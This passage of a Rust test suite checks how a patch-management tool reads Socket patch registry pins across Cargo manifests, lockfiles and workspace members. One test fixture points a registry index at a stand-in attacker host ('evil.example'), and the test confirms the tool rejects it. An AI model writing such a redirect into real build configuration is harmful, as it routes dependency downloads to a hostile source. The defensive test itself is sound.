                ("i", "1.0.0", None, None),
            ]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
    }

    /// The grant token level before the patch uuid is uuid-shaped: the LAST
    /// canonical segment (the patch) is the ref, never the token.
    #[tokio::test]
    async fn uuid_shaped_grant_token_is_not_the_patch_uuid() {
        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
        p.write(
            "Cargo.lock",
            lock(&[(
                "serde",
                "1.0.1",
                Some(&format!(
                    "sparse+https://patch.socket.dev/patch-registry/cargo/{TOKEN}/{UUID_A}/index/"
                )),
                Some(CKSUM),
            )]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
    }

    /// The pin was reverted in Cargo.toml (or moved to a user registry) but
    /// the lock still names the patch: cargo re-resolves, so no ref.
    #[tokio::test]
    async fn reverted_manifest_pin_drops_the_stale_lock_entry() {
        for decl in [
            "serde = \"1.0.1\"".to_string(),
            "serde = { version = \"1\", registry = \"my-corp\" }".to_string(),
            "[dependencies.serde]\nversion = \"1\"".to_string(),
        ] {
            let p = Project::new();
            p.write("Cargo.toml", manifest(&decl));
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
            );
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID], "{decl}");
            assert!(out.diagnostics[0].detail.contains("Cargo.lock"));
            // The stale lock entry's patch is RECOGNIZED: a redirect ledger
            // record for it is dead, not resurrected from Cargo.lock's text.
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
                Some(false),
                "{decl}"
            );
        }
    }

    /// Manifest and lock name DIFFERENT patches: both wirings are emitted
    /// so the CLI gates the package as a conflict.
    #[tokio::test]
    async fn manifest_and_lock_disagreeing_on_the_patch_emit_both() {
        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_B)));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted),
                ("pkg:cargo/serde@1.0.1", UUID_B, WiringMode::Hosted),
            ],
        );
        let toml_ref = out.refs.iter().find(|r| r.uuid == UUID_B).unwrap();
        assert_eq!(toml_ref.source_file, std::path::PathBuf::from("Cargo.toml"));
        assert!(!toml_ref.lockfile_basis_ok());
    }

    /// No declaration pins the lock's patch A, and the one pinning B
    /// cannot select the locked version: B's pin is about another version,
    /// so there is no conflict pair, and nothing routes the crate to A, so
    /// the stale lock entry is no ref. (B's pin that may select it is the
    /// conflict pair, see `manifest_and_lock_disagreeing_on_the_patch_emit_both`.)
    #[tokio::test]
    async fn another_patch_pin_excluding_the_locked_version_is_no_conflict() {
        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("serde", "=1.0.2", UUID_B)));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert!(
            diag_codes(&out).contains(&DIAG_REF_INVALID),
            "{:#?}",
            out.diagnostics
        );
        // B's pin, which the lock does not reflect, is still diagnosed.
        assert!(
            out.diagnostics
                .iter()
                .any(|d| d.code == DIAG_REF_UNATTRIBUTABLE
                    && d.file == std::path::Path::new("Cargo.toml")
                    && d.detail.contains(UUID_B)
                    && d.detail.contains("only from other Socket patches")),
            "{:#?}",
            out.diagnostics
        );
    }

    /// A well-formed Socket registry that pins nothing — beside `path`,
    /// `git` or `registry-index`, or on a `[workspace.dependencies]` entry no
    /// manifest inherits — is diagnosed, since the file reads like wiring.
    #[tokio::test]
    async fn an_ineffective_socket_registry_is_diagnosed() {
        let reg = format!("registry = \"socket-patch-{UUID_A}\"");
        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            &format!("serde = {{ path = \"../serde\", version = \"1\", {reg} }}"),
            &[],
        );
        let out = run(&p).await;
        assert!(
            out.diagnostics.iter().any(|d| d.code == DIAG_REF_INVALID
                && d.file == std::path::Path::new("crates/a/Cargo.toml")
                && d.detail.contains("pins nothing there")
                && d.detail.contains("a local path")),
            "{:#?}",
            out.diagnostics
        );

        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "[workspace]\nmembers = [\"crates/*\"]\n\n[workspace.dependencies]\n{}\n",
                pinned("serde", "1", UUID_A)
            ),
        );
        member(&p, "a", "other = \"1\"");
        let out = run(&p).await;
        assert!(
            out.diagnostics.iter().any(|d| d.code == DIAG_REF_INVALID
                && d.file == std::path::Path::new("Cargo.toml")
                && d.detail.contains("no manifest inherits")),
            "{:#?}",
            out.diagnostics
        );
    }

    /// A project-config definition of the pinned registry that indexes a
    /// different patch (or a non-Socket host) is what cargo resolves
    /// against: the lock entry is stale.
    #[tokio::test]
    async fn disagreeing_registry_definition_drops_the_ref() {
        for idx in [
            index(UUID_B),
            "sparse+https://evil.example/index/".to_string(),
        ] {
            let p = Project::new();
            p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
            );
            p.write(
                ".cargo/config.toml",
                format!("[registries.socket-patch-{UUID_A}]\nindex = \"{idx}\"\n"),
            );
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID]);
        }
    }

    /// A workspace root that declares nothing itself, with one member.
    fn workspace_with_member(p: &Project, member_deps: &str) {
        p.write("Cargo.toml", "[workspace]\nmembers = [\"crates/*\"]\n");
        member(p, "a", member_deps);
    }

    /// The hosted rewriter pins the crate in every member manifest that
    /// declares it, so a member's declaration decides like the root's. A
    /// member reverted to crates.io (the root declares nothing) makes cargo
    /// re-resolve from crates.io: no ref, diagnosed against the member, and
    /// the stale lock entry's patch is recognized (a ledger record for it is
    /// dead).
    #[tokio::test]
    async fn reverted_member_manifest_pin_drops_the_stale_lock_entry() {
        for decl in [
            "serde = \"1.0.1\"".to_string(),
            "serde = { version = \"1\", registry = \"my-corp\" }".to_string(),
        ] {
            let p = Project::new();
            workspace_with_member(&p, &decl);
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
            );
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(diag_codes(&out), vec![DIAG_REF_INVALID], "{decl}");
            assert!(
                out.diagnostics[0].detail.contains("crates/a/Cargo.toml"),
                "{:#?}",
                out.diagnostics
            );
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
                Some(false),
                "{decl}"
            );
        }
    }

    /// The member's own pin keeps the lock entry a ref; a member pin for
    /// ANOTHER patch emits the conflict pair, attributed to the member.
    #[tokio::test]
    async fn member_manifest_pins_count_like_the_roots() {
        let p = Project::new();
        workspace_with_member(&p, &pinned("serde", "1", UUID_A));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);

        let p = Project::new();
        workspace_with_member(&p, &pinned("serde", "1", UUID_B));
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted),
                ("pkg:cargo/serde@1.0.1", UUID_B, WiringMode::Hosted),
            ],
        );
        let toml_ref = out.refs.iter().find(|r| r.uuid == UUID_B).unwrap();
        assert_eq!(
            toml_ref.source_file,
            std::path::PathBuf::from("crates/a/Cargo.toml")
        );
    }

    /// The root's pin still decides when a member declares the crate under
    /// another version requirement the pin does not reach (the rewriter
    /// leaves such a declaration alone): some declaration pins the patch.
    #[tokio::test]
    async fn a_root_pin_with_an_unpinned_member_declaration_is_a_ref() {
        let p = Project::new();
        pinned_root_workspace(&p);
        member(&p, "a", "serde = \"0.9\"");
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
    }

    /// A workspace whose root and member `crates/a` declare serde with the
    /// given dependency lines, locked to Socket patch A at 1.0.1 (plus
    /// `extra` lock entries).
    fn mixed_workspace(root_dep: &str, member_dep: &str, extra: &[(&str, &str)]) -> Project {
        let p = Project::new();
        p.write("Cargo.toml", workspace_root(root_dep));
        member(&p, "a", member_dep);
        let socket = index(UUID_A);
        let mut pkgs = vec![("serde", "1.0.1", Some(socket.as_str()), Some(CKSUM))];
        pkgs.extend(
            extra
                .iter()
                .map(|(v, s)| ("serde", *v, Some(*s), Some(CKSUM))),
        );
        p.write("Cargo.lock", lock(&pkgs));
        p.write(".cargo/config.toml", registry_block(UUID_A));
        p
    }

    /// A `[patch.crates-io]` Socket pin that cargo ignores (a crates.io URL
    /// table replaces it) pins no declaration: the member's crates.io
    /// declaration is unpinned, so the ref is not attested.
    #[tokio::test]
    async fn a_shadowed_patch_pin_pins_no_declaration() {
        let patch = format!(
            "serde = \"1\"\n\n[patch.crates-io]\nserde = {{ registry = \"socket-patch-{UUID_A}\" }}\n"
        );
        let p = mixed_workspace(&patch, "serde = \"1\"", &[]);
        let out = run(&p).await;
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
        let shadowed = format!(
            "{patch}\n[patch.\"https://github.com/rust-lang/crates.io-index\"]\nother = {{ path = \"other\" }}\n"
        );
        let p = mixed_workspace(&shadowed, "serde = \"1\"", &[]);
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(
            out.unattested
                .iter()
                .any(|u| u.kind == UnattestedKind::CargoUnpinnedDeclaration),
            "{:#?}",
            out.unattested
        );
    }

    /// The one unattested mark of `out`, asserted to be patch A's `kind`
    /// mark on `purl` naming `file`.
    fn one_mark<'a>(
        out: &'a Discovery,
        kind: UnattestedKind,
        purl: &str,
        file: &str,
    ) -> &'a Unattested {
        assert_eq!(out.unattested.len(), 1, "{:#?}", out.unattested);
        let u = &out.unattested[0];
        assert_eq!(u.kind, kind);
        assert_eq!((u.purl.as_str(), u.uuid.as_str()), (purl, UUID_A));
        assert_eq!(u.file, std::path::PathBuf::from(file));
        u
    }

    /// [`one_mark`] for the hosted serde ref's
    /// [`UnattestedKind::CargoUnpinnedDeclaration`].
    fn unpinned_mark<'a>(out: &'a Discovery, file: &str) -> &'a Unattested {
        one_mark(
            out,
            UnattestedKind::CargoUnpinnedDeclaration,
            "pkg:cargo/serde@1.0.1",
            file,
        )
    }

    /// The root pins serde to Socket, but a member declares it from crates.io
    /// at a requirement the patched 1.0.1 satisfies. Cargo resolves that
    /// declaration as a separate crates.io package, so the member builds
    /// unpatched bytes: the ref stays (rollback / remove find it, the ledger
    /// claim lives) but is not attested, naming the member.
    #[tokio::test]
    async fn a_root_pin_beside_an_unpinned_member_is_unattested() {
        for member in [
            "serde = \"1\"",
            "serde = \"=1.0.1\"",
            "serde = { version = \"1\", registry = \"my-corp\" }",
            "serde = { git = \"https://github.com/serde-rs/serde\" }",
            "legacy = { package = \"serde\", version = \"1.0\" }",
        ] {
            let p = mixed_workspace(&pinned("serde", "1", UUID_A), member, &[]);
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
            );
            assert!(
                out.diagnostics.is_empty(),
                "{member}: {:#?}",
                out.diagnostics
            );
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
                Some(true),
                "{member}"
            );
            let u = unpinned_mark(&out, "crates/a/Cargo.toml");
            assert!(
                u.detail.contains("crates/a/Cargo.toml declares serde")
                    && u.detail
                        .contains(&format!("not registry \"socket-patch-{UUID_A}\""))
                    && !u.detail.contains("already locks"),
                "{member}: {}",
                u.detail
            );
        }
        let p = mixed_workspace(&pinned("serde", "1", UUID_A), "serde = \"1\"", &[]);
        let u = &run(&p).await.unattested[0];
        assert!(
            u.detail.contains("serde \"1\" from crates.io"),
            "{}",
            u.detail
        );
    }

    /// The mirror image: a member pins serde, the root declares it from
    /// crates.io. The root's declaration builds unpatched bytes.
    #[tokio::test]
    async fn a_member_pin_beside_an_unpinned_root_is_unattested() {
        let p = mixed_workspace("serde = \"1.0\"", &pinned("serde", "1", UUID_A), &[]);
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        let u = unpinned_mark(&out, "Cargo.toml");
        assert!(
            u.detail
                .contains("Cargo.toml declares serde \"1.0\" from crates.io"),
            "{}",
            u.detail
        );
    }

    /// What the hosted rewriter writes — every declaration pinned — is
    /// attested; so is a pin beside an unpinned declaration that the
    /// patched version cannot satisfy (cargo resolves it to another
    /// version, never this one).
    #[tokio::test]
    async fn every_declaration_pinned_is_attested() {
        for (root, member) in [
            (pinned("serde", "1", UUID_A), pinned("serde", "1.0", UUID_A)),
            (pinned("serde", "1", UUID_A), "serde = \"0.9\"".to_string()),
            (
                pinned("serde", "1", UUID_A),
                "serde = \">=1.0.2\"".to_string(),
            ),
            // A `[patch]` registry entry redirects declarations; it declares
            // no dependency of its own.
            (
                format!(
                    "{}\n\n[patch.crates-io]\nserde = {{ version = \"1\", registry = \"my-corp\" }}",
                    pinned("serde", "1", UUID_A)
                ),
                pinned("serde", "1", UUID_A),
            ),
        ] {
            let p = mixed_workspace(&root, &member, &[]);
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
            );
            assert!(out.unattested.is_empty(), "{member}: {:#?}", out.unattested);
            assert!(
                out.diagnostics.is_empty(),
                "{member}: {:#?}",
                out.diagnostics
            );
        }
    }

    /// The lock already holds the member's crates.io copy at the patched
    /// version beside the Socket entry: the crates.io-twin rule (#679)
    /// withholds the ref (shadowed, its diagnostic naming that lock entry)
    /// and no unattested mark is added for a ref that no longer stands.
    #[tokio::test]
    async fn a_locked_same_version_twin_is_left_to_the_twin_rule() {
        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            "serde = \"1\"",
            &[("1.0.1", CRATES_IO)],
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(out.shadowed.len(), 1, "{:#?}", out.shadowed);
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
        assert!(
            out.diagnostics
                .iter()
                .any(|d| d.code == DIAG_REF_UNATTRIBUTABLE
                    && d.detail.contains(&format!("serde 1.0.1 ({CRATES_IO})"))),
            "{:#?}",
            out.diagnostics
        );
    }

    /// The remedy follows what a re-scan can do: the hosted rewriter pins a
    /// crates.io declaration whose requirement selects only the patched
    /// version, but refuses one that also matches another locked version
    /// (`redirect_cargo_toml_dep_unrewritable`), one from another registry
    /// or `registry-index`, and a path / git one.
    #[tokio::test]
    async fn the_remedy_says_whether_a_rescan_can_pin_it() {
        let p = mixed_workspace(&pinned("serde", "=1.0.1", UUID_A), "serde = \"1\"", &[]);
        let u = run(&p).await.unattested.remove(0);
        assert!(
            u.detail.contains("re-run `socket-patch scan`"),
            "{}",
            u.detail
        );
        // `registry = "crates-io"` is crates.io, which a re-scan re-pins
        // (#386).
        let p = mixed_workspace(
            &pinned("serde", "=1.0.1", UUID_A),
            "serde = { version = \"1\", registry = \"crates-io\" }",
            &[],
        );
        let u = run(&p).await.unattested.remove(0);
        assert!(
            u.detail.contains("re-run `socket-patch scan`"),
            "{}",
            u.detail
        );

        // `"1"` also matches the crates.io 1.0.200 locked beside it.
        let p = mixed_workspace(
            &pinned("serde", "=1.0.1", UUID_A),
            "serde = \"1\"",
            &[("1.0.200", CRATES_IO)],
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        let u = unpinned_mark(&out, "crates/a/Cargo.toml");
        assert!(
            u.detail.contains("also matches serde 1.0.200")
                && u.detail.contains("roll the patch back")
                && !u.detail.contains("re-run `socket-patch scan`"),
            "{}",
            u.detail
        );

        for (member, from) in [
            (
                "serde = { version = \"1\", registry = \"my-corp\" }",
                "from registry `my-corp`",
            ),
            (
                "serde = { version = \"1\", registry-index = \"https://corp.example/index\" }",
                "from the registry index https://corp.example/index",
            ),
            ("serde = { path = \"../serde\" }", "from a local path"),
        ] {
            let p = mixed_workspace(&pinned("serde", "1", UUID_A), member, &[]);
            let out = run(&p).await;
            let u = unpinned_mark(&out, "crates/a/Cargo.toml");
            assert!(
                u.detail.contains(from)
                    && u.detail.contains("roll the patch back")
                    && !u.detail.contains("re-run `socket-patch scan`"),
                "{member}: {}",
                u.detail
            );
        }
        // Every unpinned declaration passes on its own, but the rewriter
        // refuses the dependency over the PIN's own requirement (`"1"` also
        // matches the crates.io 1.0.200), so a re-scan pins nothing.
        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            "serde = \"=1.0.1\"",
            &[("1.0.200", CRATES_IO)],
        );
        let out = run(&p).await;
        let u = unpinned_mark(&out, "crates/a/Cargo.toml");
        assert!(
            u.detail.contains("cannot pin serde (Cargo.toml:")
                && u.detail.contains("roll the patch back")
                && !u.detail.contains("re-run `socket-patch scan`"),
            "{}",
            u.detail
        );
    }

    /// A declaration that names the Socket registry but also a `path`,
    /// `git` or `registry-index` source is not a pin (the hosted rewriter's
    /// own check): cargo builds that source. Beside a real pin it withholds
    /// the statement; alone it still keeps the ref (Socket's wiring is
    /// present) but never attests it.
    #[tokio::test]
    async fn a_socket_registry_beside_another_source_is_not_a_pin() {
        let reg = format!("registry = \"socket-patch-{UUID_A}\"");
        for extra in [
            "path = \"../serde\"",
            "git = \"https://github.com/serde-rs/serde\"",
            "registry-index = \"https://corp.example/index\"",
        ] {
            let member = format!("serde = {{ version = \"1\", {reg}, {extra} }}");
            let p = mixed_workspace(&pinned("serde", "1", UUID_A), &member, &[]);
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
            );
            let u = unpinned_mark(&out, "crates/a/Cargo.toml");
            assert!(
                u.detail.contains(&format!(
                    "which overrides its registry = \"socket-patch-{UUID_A}\""
                )),
                "{extra}: {}",
                u.detail
            );

            let p = Project::new();
            p.write("Cargo.toml", manifest(&member));
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
            );
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
            );
            unpinned_mark(&out, "Cargo.toml");
        }
    }

    /// A `[workspace.dependencies]` entry is a template: cargo resolves it
    /// only for a manifest that inherits it (`workspace = true`). An
    /// unpinned template nobody inherits builds nothing; an inherited one
    /// does.
    #[tokio::test]
    async fn an_unpinned_workspace_template_counts_only_when_inherited() {
        for (member_dep, inherited) in [
            ("other = \"1\"", false),
            ("serde = { workspace = true }", true),
        ] {
            let p = Project::new();
            p.write(
                "Cargo.toml",
                format!(
                    "[workspace]\nmembers = [\"crates/*\"]\n\n[workspace.dependencies]\n\
                     serde = \"1\"\n\n[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n\
                     [dependencies]\n{}\n",
                    pinned("serde", "1", UUID_A)
                ),
            );
            member(&p, "a", member_dep);
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
            );
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
            );
            if inherited {
                unpinned_mark(&out, "Cargo.toml");
            } else {
                assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
            }
        }
    }

    /// The root pins the lock's patch A, a member pins ANOTHER patch B for
    /// the same version: the files disagree, so both wirings are emitted
    /// and the CLI's conflict gate refuses to pick one. A member pin whose
    /// requirement excludes the locked version is about another version.
    #[tokio::test]
    async fn a_member_pinned_to_another_patch_is_a_conflict_pair() {
        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            &pinned("serde", "1", UUID_B),
            &[],
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted),
                ("pkg:cargo/serde@1.0.1", UUID_B, WiringMode::Hosted),
            ],
        );
        let b = out.refs.iter().find(|r| r.uuid == UUID_B).unwrap();
        assert_eq!(
            b.source_file,
            std::path::PathBuf::from("crates/a/Cargo.toml")
        );
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);

        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            &pinned("serde", "0.9", UUID_B),
            &[],
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );

        // The lock resolves the member's B pin too, at another version: B's
        // registry serves only that version, a separate patched package
        // with its own ref, not a conflict over 1.0.1.
        let b_index = index(UUID_B);
        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            &pinned("serde", "1", UUID_B),
            &[("1.0.5", b_index.as_str())],
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted),
                ("pkg:cargo/serde@1.0.5", UUID_B, WiringMode::Hosted),
            ],
        );
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
    }

    /// A manifest under `.socket/` (a path dependency into Socket's own
    /// tree, as a vendored copy is) is not a declaration the hosted
    /// rewriter pins, so it never decides: its unpinned `serde = "1"` does
    /// not contest the root's pin, and by itself it routes nothing.
    #[tokio::test]
    async fn manifests_under_dot_socket_are_not_declarations() {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            manifest("local = { path = \".socket/local\" }"),
        );
        p.write(
            ".socket/local/Cargo.toml",
            "[package]\nname = \"local\"\nversion = \"0.1.0\"\n\n[dependencies]\nserde = \"1\"\n",
        );
        p.write(
            "Cargo.lock",
            lock(&[("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM))]),
        );
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_UNATTRIBUTABLE]);

        p.write(
            "Cargo.toml",
            manifest(&format!(
                "local = {{ path = \".socket/local\" }}\n{}",
                pinned("serde", "1", UUID_A)
            )),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
    }

    /// With no lock, a member's pin is an unlocked pin carrying the member's
    /// requirement, attributed to the member manifest.
    #[tokio::test]
    async fn lockless_member_pin_is_an_unlocked_pin() {
        let p = Project::new();
        workspace_with_member(&p, &pinned("serde", "1", UUID_A));
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(out.unlocked_pins.len(), 1, "{:#?}", out.unlocked_pins);
        let pin = &out.unlocked_pins[0];
        assert_eq!(pin.file, std::path::PathBuf::from("crates/a/Cargo.toml"));
        assert_eq!(pin.version_reqs, vec!["1".to_string()]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_UNATTRIBUTABLE]);
        assert_eq!(
            out.diagnostics[0].file,
            std::path::PathBuf::from("crates/a/Cargo.toml")
        );
    }

    /// A workspace whose root pins `serde` and declares `crates/*` members.
    fn pinned_root_workspace(p: &Project) {
        p.write("Cargo.toml", workspace_root(&pinned("serde", "1", UUID_A)));
    }

    fn member(p: &Project, dir: &str, deps: &str) {
        p.write(
            &format!("crates/{dir}/Cargo.toml"),
            format!("[package]\nname = \"{dir}\"\nversion = \"0.1.0\"\n\n[dependencies]\n{deps}\n"),
        );
    }

    /// A member's unpinned declaration at a version the pin does not reach
    /// (`serde = "0.9"` beside the root's pinned `serde = "1"`, which the
    /// rewriter leaves alone) keeps the lockless pin; it only excludes the
    /// versions it accepts. One that accepts the record's version, or that has
    /// no requirement at all (a git dependency), leaves the record unrouted.
    #[tokio::test]
    async fn lockless_pin_survives_a_member_declaring_another_version() {
        let record = "pkg:cargo/serde@1.0.1";
        for (member_decl, live) in [
            ("serde = \"0.9\"", true),
            ("serde = \"1.0\"", false),
            ("serde = { git = \"https://example.com/serde\" }", false),
        ] {
            let p = Project::new();
            pinned_root_workspace(&p);
            member(&p, "a", member_decl);
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(
                out.hosted_claim(record, UUID_A),
                Some(live),
                "{member_decl}: {:#?}",
                out.unlocked_pins
            );
        }
        let p = Project::new();
        pinned_root_workspace(&p);
        member(&p, "a", "serde = \"0.9\"");
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert_eq!(out.unlocked_pins.len(), 1);
        assert_eq!(out.unlocked_pins[0].excluded_reqs, vec!["0.9".to_string()]);
        assert_eq!(
            out.hosted_claim("pkg:cargo/serde@0.9.5", UUID_A),
            Some(false),
            "the member resolves 0.9 from crates.io"
        );
    }

    /// A `socket-patch-<uuid>` registry beside `path`, `git` or
    /// `registry-index` is no pin (cargo builds the path / git / index
    /// source; the rewriter's own pinned check agrees): lockless, such a
    /// member declaration is an unpinned one, so it excludes the versions it
    /// accepts (all of them with no requirement), and alone it makes no
    /// lockless pin at all.
    #[tokio::test]
    async fn lockless_path_or_git_beside_a_socket_registry_is_no_pin() {
        let record = "pkg:cargo/serde@1.0.1";
        let reg = format!("registry = \"socket-patch-{UUID_A}\"");
        for member_decl in [
            format!("serde = {{ path = \"../serde\", version = \"1\", {reg} }}"),
            format!("serde = {{ git = \"https://example.com/serde\", {reg} }}"),
            format!(
                "serde = {{ version = \"1\", registry-index = \"sparse+https://x.example/\", {reg} }}"
            ),
        ] {
            let p = Project::new();
            pinned_root_workspace(&p);
            member(&p, "a", &member_decl);
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(
                out.hosted_claim(record, UUID_A),
                Some(false),
                "{member_decl}: {:#?}",
                out.unlocked_pins
            );
        }
        // The member's overridden registry alone: no pin anywhere.
        let p = Project::new();
        workspace_with_member(
            &p,
            &format!("serde = {{ path = \"../serde\", version = \"1\", {reg} }}"),
        );
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert!(out.unlocked_pins.is_empty(), "{:#?}", out.unlocked_pins);
    }

    /// A `[workspace.dependencies]` template no manifest inherits declares
    /// nothing cargo resolves: lockless, a Socket-pinned one makes no pin,
    /// and an unpinned one excludes no version from the root's pin. Once a
    /// member inherits the pinned template, it is the pin.
    #[tokio::test]
    async fn lockless_uninherited_template_is_not_a_declaration() {
        let template = |dep: &str| {
            format!("[workspace]\nmembers = [\"crates/*\"]\n\n[workspace.dependencies]\n{dep}\n")
        };
        let p = Project::new();
        p.write("Cargo.toml", template(&pinned("serde", "1", UUID_A)));
        member(&p, "a", "other = \"1\"");
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert!(out.unlocked_pins.is_empty(), "{:#?}", out.unlocked_pins);

        let p = Project::new();
        p.write("Cargo.toml", template(&pinned("serde", "1", UUID_A)));
        member(&p, "a", "serde = { workspace = true }");
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert_eq!(out.unlocked_pins.len(), 1, "{:#?}", out.unlocked_pins);
        assert_eq!(
            out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
            Some(true)
        );

        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "[workspace]\nmembers = [\"crates/*\"]\n\n[workspace.dependencies]\n\
                 serde = \"1\"\n\n[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n\
                 [dependencies]\n{}\n",
                pinned("serde", "1", UUID_A)
            ),
        );
        member(&p, "a", "other = \"1\"");
        p.write(".cargo/config.toml", registry_block(UUID_A));
        let out = run(&p).await;
        assert_eq!(out.unlocked_pins.len(), 1, "{:#?}", out.unlocked_pins);
        assert!(out.unlocked_pins[0].excluded_reqs.is_empty());
        assert_eq!(
            out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
            Some(true)
        );
    }

    /// The root and two members pin the same patch — one lockless pin carrying
    /// every requirement, one diagnostic listing each manifest once.
    #[tokio::test]
    async fn one_lockless_pin_and_diagnostic_per_crate_and_patch() {
        let p = Project::new();
        pinned_root_workspace(&p);
        member(&p, "a", &pinned("serde", "1.0", UUID_A));
        member(
            &p,
            "b",
            &format!(
                "{}\n\n[dev-dependencies]\n{}",
                pinned("serde", "1", UUID_A),
                pinned("serde", "1", UUID_A)
            ),
        );
